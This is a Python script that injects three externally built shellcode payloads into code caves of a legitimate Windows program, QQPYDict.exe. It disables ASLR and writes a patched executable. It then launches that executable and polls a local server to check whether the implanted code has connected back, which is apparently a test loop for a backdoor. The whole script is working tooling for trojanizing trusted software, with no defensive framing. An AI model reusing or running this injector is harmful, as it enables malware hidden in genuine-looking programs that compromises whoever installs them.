
#!/usr/bin/env python3
from ctypes.wintypes import BOOL
from logging import config
import subprocess
from tkinter import messagebox
from typing import Dict, Tuple
import pefile
import json
import struct
import os
import requests
import psutil

class Config:
    """
    将所有配置项集中管理，方便修改。
    """
    TARGET_PE = "QQPYDict.exe"
    OUTPUT_PE = "abcpatched_final.exe"
    CAVES_JSON_SUFFIX = ".json"  # 用于构建函数信息文件名, e.g., QQPYDict.exe.json
    USED_CAVES_JSON = "used_caves.json"
    # Shellcode 的配置, RVA 将被动态查找并填充
    MAIN_SHELLCODE = {
        "name": "Main Shellcode",
        "bin_file": "shellcode-payload.bin",
        "json_file": "shellcode_info.json",
    }

    SECOND_SHELLCODE = {
        "name": "Second Shellcode",
        "bin_file": "second.bin",
        "json_file": "second.json",
    }
    
    FINDHASH_SHELLCODE = {
        "name": "FindHash Shellcode",
        "bin_file": "FindHash.bin",
        "json_file": "FindHash.json",
    }

def find_suitable_code_caves(pe: pefile.PE, main_sc_config: dict, second_sc_config: dict, findhash_sc_config: dict) -> Dict[str, int] | None:
    """
    从JSON文件中查找三个独立的、足够大的代码空间来容纳三段shellcode。
    - Main Shellcode: 从前往后找最合适的。
    - Second Shellcode: 从后往前找最合适的。
    - FindHash Shellcode: 从后往前找最合适的，以增加与Main的距离。
    - 会跳过 previously used 的地址。
    """
    caves_json_file = Config.TARGET_PE + Config.CAVES_JSON_SUFFIX
    print(f"\n[*] Searching for three suitable code caves using '{caves_json_file}'...")

    try:
        # 1. 获取三段shellcode的实际大小
        main_size = os.path.getsize(main_sc_config['bin_file'])
        second_size = os.path.getsize(second_sc_config['bin_file'])
        findhash_size = os.path.getsize(findhash_sc_config['bin_file'])

        print(f"    - Required sizes: '{main_sc_config['name']}'={main_size}, '{second_sc_config['name']}'={second_size}, '{findhash_sc_config['name']}'={findhash_size} bytes.")

        # 2. 读取并解析可用的代码空间列表
        with open(caves_json_file, 'r') as f:
            available_caves = json.load(f)
        for cave in available_caves:
            cave['start_address'] = int(str(cave['start_address']), 16)

        # 3. 读取已使用的地址列表，以便排除它们
        used_addresses = set()
        try:
            with open(Config.USED_CAVES_JSON, 'r') as f:
                used_addresses = set(json.load(f))
            print(f"    - Found {len(used_addresses)} previously used addresses to exclude.")
        except (FileNotFoundError, json.JSONDecodeError):
            print("    - No previously used addresses found, starting fresh.")

    except FileNotFoundError as e:
        print(f"    - [!] Error: Cannot find a required file: {e.filename}.")
        return None
    except Exception as e:
        print(f"    - [!] Error processing input files: {e}")
        return None

    # 4. 寻找合适的空间
    oep_rva = pe.OPTIONAL_HEADER.AddressOfEntryPoint
    print(f"    - Excluding original entry point: 0x{oep_rva:X}")

    # 筛选出所有符合基本条件的候选空间 (大小足够, 非OEP, 未被使用)
    candidates = [
        c for c in available_caves 
        if c['start_address'] != oep_rva and c['start_address'] not in used_addresses
    ]

    # 为 main shellcode 筛选并排序：按大小升序（最匹配），然后按地址升序（从前往后）
    main_candidates = sorted(
        [c for c in candidates if c['size'] >= main_size],
        key=lambda x: (x['size'], x['start_address'])
    )

    # 为 second shellcode 筛选并排序：按大小升序（最匹配），然后按地址降序（从后往前）
    second_candidates = sorted(
        [c for c in candidates if c['size'] >= second_size],
        key=lambda x: (x['size'], -x['start_address']) # 对地址取负值来实现降序
    )
    
    # 为 FindHash shellcode 筛选并排序：按大小升序（最匹配），然后按地址降序（从后往前）
    findhash_candidates = sorted(
        [c for c in candidates if c['size'] >= findhash_size],
        key=lambda x: (x['size'], -x['start_address']) # 对地址取负值来实现降序
    )

    if not main_candidates:
        print("    - [!] Error: No suitable code cave found for the main shellcode.")
        return None
    if not second_candidates:
        print("    - [!] Error: No suitable code cave found for the second shellcode.")
        return None
    if not findhash_candidates:
        print("    - [!] Error: No suitable code cave found for the FindHash shellcode.")
        return None

    # 5. 遍历候选列表，找到第一个不冲突的组合
    # 由于列表已经按优先级排好序，第一个找到的组合就是最佳组合
    for main_cave in main_candidates:
        for second_cave in second_candidates:
            # 预检查，如果前两个地址相同，则跳过内层循环，提高效率
            if main_cave['start_address'] == second_cave['start_address']:
                continue
            
            for findhash_cave in findhash_candidates:
                # 检查第三个地址是否与前两个地址冲突
                if (findhash_cave['start_address'] != main_cave['start_address'] and
                    findhash_cave['start_address'] != second_cave['start_address']):
                    
                    # 找到了一个有效的三元组组合
                    found_rvas = {
                        'main': main_cave['start_address'],
                        'second': second_cave['start_address'],
                        'findhash': findhash_cave['start_address']
                    }
                    print(f"[+] Found suitable locations:")
                    print(f"    - '{main_sc_config['name']}' will be injected at RVA 0x{found_rvas['main']:X} (Size: {main_cave['size']})")
                    print(f"    - '{second_sc_config['name']}' will be injected at RVA 0x{found_rvas['second']:X} (Size: {second_cave['size']})")
                    print(f"    - '{findhash_sc_config['name']}' will be injected at RVA 0x{found_rvas['findhash']:X} (Size: {findhash_cave['size']})")
                    return found_rvas

    print("    - [!] Error: Found suitable caves for each shellcode, but could not find three *distinct* locations.")
    return None

def process_and_patch_shellcode(pe: pefile.PE, shellcode_config: dict) -> Tuple[bytes, dict, int]:
    """
    一个通用的函数，用于加载、重定位并返回处理后的Shellcode。
    """
    bin_file = shellcode_config["bin_file"]
    json_file = shellcode_config["json_file"]
    base_rva = shellcode_config["rva"]

    print(f"\n[*] Processing shellcode from '{bin_file}' at RVA 0x{base_rva:X}...")

    try:
        with open(bin_file, 'rb') as f:
            shellcode_bytes = f.read()
        with open(json_file, 'r') as f:
            shellcode_info = json.load(f)
    except FileNotFoundError as e:
        print(f"    - [!] Error: Cannot find file {e.filename}. Aborting.")
        raise
    
    patched_shellcode = bytearray(shellcode_bytes)
    runtime_base_va = pe.OPTIONAL_HEADER.ImageBase + base_rva
    print(f"    - Shellcode runtime base VA for relocation is: 0x{runtime_base_va:X}")

    if 'relocations' in shellcode_info and shellcode_info['relocations']:
        for reloc_offset in shellcode_info['relocations']:
            current_val_bytes = patched_shellcode[reloc_offset : reloc_offset + 4]
            relative_offset = struct.unpack('<L', current_val_bytes)[0]
            final_addr = runtime_base_va + relative_offset
            patched_shellcode[reloc_offset : reloc_offset + 4] = struct.pack('<L', final_addr)
            print(f"    - Relocated address at offset {reloc_offset}: relative 0x{relative_offset:X} -> final VA 0x{final_addr:X}")
    else:
        print("    - No relocations found in metadata.")

    return bytes(patched_shellcode), shellcode_info, runtime_base_va

def inject_bytes_at_rva(pe: pefile.PE, rva: int, data: bytes):
    """
    在指定的RVA处注入字节。
    """
    try:
        offset = pe.get_offset_from_rva(rva)
        print(f"[*] Injecting {len(data)} bytes at RVA 0x{rva:X} (File Offset: 0x{offset:X})")
        pe.set_bytes_at_offset(offset, data)
    except pefile.PEFormatError:
        print(f"[!] Error: Cannot map RVA 0x{rva:X} to a file offset.")
        raise

def 关闭重定位(pe:pefile.PE,检测是否退出:BOOL):
    """
    检查并禁用ASLR，确保ImageBase稳定。
    """
    dynamic_base_flag = pefile.DLL_CHARACTERISTICS['IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE']
    if pe.OPTIONAL_HEADER.DllCharacteristics & dynamic_base_flag:
        if 检测是否退出 == TRUE:
            print("[!] Critical: ASLR is enabled. The script requires ASLR to be disabled to ensure predictable addresses.")
            exit()
        print("    - ASLR (DYNAMIC_BASE flag) is currently ENABLED.")
        pe.OPTIONAL_HEADER.DllCharacteristics &= ~dynamic_base_flag
        print("    - ASLR (DYNAMIC_BASE flag) has been DISABLED.")
    else:
        print("    - ASLR (DYNAMIC_BASE flag) is already DISABLED.")

def 处理pe():
    """
    主执行函数
    """
    try:
        print(f"[*] Loading target PE: {Config.TARGET_PE}")
        pe = pefile.PE(Config.TARGET_PE)
        关闭重定位(pe, False) # 检查并尝试关闭ASLR，但不强制退出

        # --- 步骤 1: 动态查找三个注入点 ---
        found_rvas = find_suitable_code_caves(pe, Config.MAIN_SHELLCODE, Config.SECOND_SHELLCODE, Config.FINDHASH_SHELLCODE)
        if not found_rvas:
            print("\n[!] Critical: Failed to find suitable injection locations. Aborting.")
            return

        # 将找到的RVA更新到配置中
        Config.MAIN_SHELLCODE['rva'] = found_rvas['main']
        Config.SECOND_SHELLCODE['rva'] = found_rvas['second']
        Config.FINDHASH_SHELLCODE['rva'] = found_rvas['findhash']

        # --- 步骤 2: 处理并注入 FindHash Shellcode (无依赖) ---
        findhash_shellcode_bytes, findhash_shellcode_info, findhash_runtime_base_va = process_and_patch_shellcode(pe, Config.FINDHASH_SHELLCODE)
        
        findhash_export_offset = findhash_shellcode_info["exports"]["FindHash"]
        findhash_va = findhash_runtime_base_va + findhash_export_offset
        print(f"[+] Calculated 'FindHash' function VA: 0x{findhash_va:X}")

        inject_bytes_at_rva(pe, Config.FINDHASH_SHELLCODE["rva"], findhash_shellcode_bytes)

        # --- 步骤 3: 处理、链接并注入 Second Shellcode (依赖 FindHash) ---
        second_shellcode_bytes, second_shellcode_info, second_runtime_base_va = process_and_patch_shellcode(pe, Config.SECOND_SHELLCODE)
        
        # 计算 InitEnv 的 VA 供 Main Shellcode 使用
        init_env_export_offset = second_shellcode_info["exports"]["InitEnv"]
        init_env_va = second_runtime_base_va + init_env_export_offset
        print(f"[+] Calculated 'InitEnv' function VA: 0x{init_env_va:X}")

        # 将 FindHash 函数的地址链接到 Second Shellcode
        print(f"\n[*] Linking 'FindHash' VA into second shellcode...")
        # 假设 second.json 中有一个导出项叫 'm_pfn_FindHash' 用于接收地址
        s_pfn_findhash_offset = second_shellcode_info['exports']['FindHash']
        
        second_shellcode_patched = bytearray(second_shellcode_bytes)
        second_shellcode_patched[s_pfn_findhash_offset : s_pfn_findhash_offset + 4] = struct.pack('<L', findhash_va)
        print(f"    - Patched VA 0x{findhash_va:X} at offset {s_pfn_findhash_offset} in second shellcode.")

        inject_bytes_at_rva(pe, Config.SECOND_SHELLCODE["rva"], bytes(second_shellcode_patched))

        # --- 步骤 4: 处理、链接并注入 Main Shellcode (依赖 Second) ---
        main_shellcode_bytes, main_shellcode_info, _ = process_and_patch_shellcode(pe, Config.MAIN_SHELLCODE)
        
        print(f"\n[*] Linking 'InitEnv' VA into main shellcode...")
        m_pfn_initenv_offset = main_shellcode_info['exports']['m_pfn_InitEnv']
        
        main_shellcode_patched_final = bytearray(main_shellcode_bytes)
        main_shellcode_patched_final[m_pfn_initenv_offset : m_pfn_initenv_offset + 4] = struct.pack('<L', init_env_va)
        print(f"    - Patched VA 0x{init_env_va:X} at offset {m_pfn_initenv_offset} in main shellcode.")

        inject_bytes_at_rva(pe, Config.MAIN_SHELLCODE["rva"], bytes(main_shellcode_patched_final))

        # --- 步骤 5: 保存修改后的文件 ---
        print(f"\n[*] Writing final patched PE to: {Config.OUTPUT_PE}")
        pe.write(Config.OUTPUT_PE)
        print(f"\n[SUCCESS] PE file '{Config.OUTPUT_PE}' patched successfully.")

        # --- 步骤 6: 记录本次使用的全部地址 ---
        print(f"[*] Recording used addresses to '{Config.USED_CAVES_JSON}'...")
        try:
            with open(Config.USED_CAVES_JSON, 'r') as f:
                used_list = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            used_list = []
        
        used_set = set(used_list)
        used_set.add(found_rvas['main'])
        used_set.add(found_rvas['second'])
        used_set.add(found_rvas['findhash'])
        print("{:x}".format(found_rvas['main']))
        with open(Config.USED_CAVES_JSON, 'w') as f:
            json.dump(list(used_set), f, indent=4)
        print("    - Successfully updated used addresses record.")

    except KeyError as e:
        print(f"\n[!] An unexpected error occurred: Missing key {e} in a JSON file.")
        print("    - Please check if your shellcode JSON files ('shellcode_info.json', 'second.json', 'FindHash.json') contain all required 'exports' keys (e.g., 'm_pfn_FindHash', 'm_pfn_InitEnv').")
    except Exception as e:
        print(f"\n[!] An unexpected error occurred: {e}")
    finally:
        if 'pe' in locals() and pe:
            pe.close()

def 检测是否成功() -> bool:
    """
    检查服务端的 /status 接口，
    如果 server_running 为 true 且 connected_clients > 0，则返回 True。
    否则返回 False。
    """
    url = "http://127.0.0.1:8000/status"  # FastAPI 服务的地址
    try:
        # 发送 GET 请求，设置一个较短的超时时间（例如5秒）
        response = requests.get(url, timeout=0.05)

        # 确保请求成功 (HTTP 状态码 200)
        if response.status_code == 200:
            data = response.json()
            print(f"server data:{data}")
            # 检查核心逻辑
            if data.get("server_running") is True and data.get("connected_clients", 0) > 0:
                return True
    except requests.exceptions.RequestException as e:
        # 处理网络错误，例如连接失败、超时等
        print(f"请求失败: {e}")
        return False
    except Exception as e:
        # 处理其他可能的错误，例如 JSON 解析失败
        print(f"发生未知错误: {e}")
        return False
    
    # 如果以上条件都不满足，则返回 False
    return False

def 检测并结束进程():
    """
    通过进程名检查并结束目标进程。
    """
    process_name = Config.OUTPUT_PE
    print(f"进程管理：正在查找并结束名为 '{process_name}' 的进程...")
    
    found_and_terminated = False
    # 遍历所有正在运行的进程
    for proc in psutil.process_iter(['pid', 'name']):
        try:
            # 不区分大小写地比较进程名
            if proc.info['name'].lower() == process_name.lower():
                print(f"进程管理：发现正在运行的进程 (PID: {proc.pid})，正在结束它...")
                p = psutil.Process(proc.pid)
                p.terminate()  # 发送终止信号
                p.wait(timeout=3)  # 等待进程结束
                print(f"进程管理：进程 {proc.pid} 已成功结束。")
                found_and_terminated = True
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.TimeoutExpired) as e:
            print(f"进程管理：结束进程 {proc.pid} 时出错: {e}")

    if not found_and_terminated:
        print(f"进程管理：未找到名为 '{process_name}' 的正在运行的进程。")

def 启动进程():
    subprocess.Popen(Config.OUTPUT_PE)

import time

def main():
    检测并结束进程()
    处理pe()
    启动进程()

    # --- 改进的检测逻辑 ---
    timeout_seconds = 1  # 设置一个10秒的超时时间
    start_time = time.time()
    success = False
    print(f"[*] Waiting for process to connect (timeout: {timeout_seconds}s)...")

    while time.time() - start_time < timeout_seconds:
        if 检测是否成功():
            print("\n[SUCCESS] Process connected successfully!")
            success = True
            break  # 成功，跳出循环
        #time.sleep(1)  # 每隔1秒检查一次

    检测并结束进程()
    if not success:
        print(f"\n[!] Timeout: Process did not connect within {timeout_seconds} seconds.")
    else:
        messagebox.showinfo("操作完成", "成功")


if __name__ == '__main__':
    main()
    